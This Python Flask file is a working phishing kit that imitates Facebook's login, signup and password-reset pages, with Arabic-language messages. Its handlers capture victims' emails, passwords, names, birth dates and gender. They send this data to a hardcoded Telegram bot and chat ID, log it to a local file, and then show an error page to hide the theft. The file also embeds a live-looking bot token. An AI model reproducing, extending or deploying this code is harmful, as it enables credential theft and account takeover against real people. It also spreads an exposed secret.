from flask import Flask, render_template, request
import requests
import os

app = Flask(__name__)

TELEGRAM_BOT_TOKEN = "8544409166:AAEpGs-1fChYru61qrwfxfjtVdX0uY1uzTg"
TELEGRAM_CHAT_ID = "5347952447"

def send_telegram_message(message):
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
    data = {"chat_id": TELEGRAM_CHAT_ID, "text": message}
    try:
        requests.post(url, data=data)
    except:
        pass

@app.route("/")
def login_form():
    return render_template("login.html")

@app.route("/submit", methods=["POST"])
def handle_login():
    email = request.form.get("email", "")
    password = request.form.get("password", "")
    message = f"🔔 تسجيل دخول فيسبوك جديد!\n\n📧 البريد/الهاتف: {email}\n🔑 كلمة السر: {password}"
    send_telegram_message(message)
    try:
        with open("data.txt", "a", encoding="utf-8") as f:
            f.write(f"البريد/الهاتف: {email} | كلمة السر: {password}\n")
    except:
        pass
    return render_template("error.html")

# صفحة إنشاء الحساب
@app.route("/signup")
def signup_form():
    return render_template("signup.html")

@app.route("/signup-submit", methods=["POST"])
def handle_signup():
    firstname = request.form.get("firstname", "")
    lastname = request.form.get("lastname", "")
    email = request.form.get("email", "")
    email_confirm = request.form.get("email_confirm", "")
    password = request.form.get("password", "")
    day = request.form.get("day", "")
    month = request.form.get("month", "")
    year = request.form.get("year", "")
    gender = request.form.get("gender", "غير محدد")
    
    months = {
        '1': 'يناير', '2': 'فبراير', '3': 'مارس', '4': 'أبريل',
        '5': 'مايو', '6': 'يونيو', '7': 'يوليو', '8': 'أغسطس',
        '9': 'سبتمبر', '10': 'أكتوبر', '11': 'نوفمبر', '12': 'ديسمبر'
    }
    
    month_name = months.get(month, month)
    
    message = f"""📝 إنشاء حساب فيسبوك جديد!

👤 الاسم: {firstname} {lastname}
📧 البريد/الهاتف: {email}
✅ تأكيد البريد/الهاتف: {email_confirm}
🔑 كلمة السر: {password}
🎂 تاريخ الميلاد: {day} {month_name} {year}
⚧️ الجنس: {gender}"""
    
    send_telegram_message(message)
    
    try:
        with open("data.txt", "a", encoding="utf-8") as f:
            f.write(f"إنشاء حساب - الاسم: {firstname} {lastname} | البريد/الهاتف: {email} | تأكيد: {email_confirm} | كلمة السر: {password} | الميلاد: {day}/{month}/{year} | الجنس: {gender}\n")
    except:
        pass
    
    return render_template("error.html")

# صفحة نسيت كلمة السر
@app.route("/forgot")
def forgot_form():
    return render_template("forgot.html")

@app.route("/forgot-submit", methods=["POST"])
def handle_forgot():
    search_email = request.form.get("search_email", "")
    
    message = f"🔍 طلب استعادة كلمة سر!\n\n📧 البريد/الهاتف: {search_email}"
    send_telegram_message(message)
    
    try:
        with open("data.txt", "a", encoding="utf-8") as f:
            f.write(f"استعادة كلمة سر - البريد/الهاتف: {search_email}\n")
    except:
        pass
    
    return render_template("error.html")

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)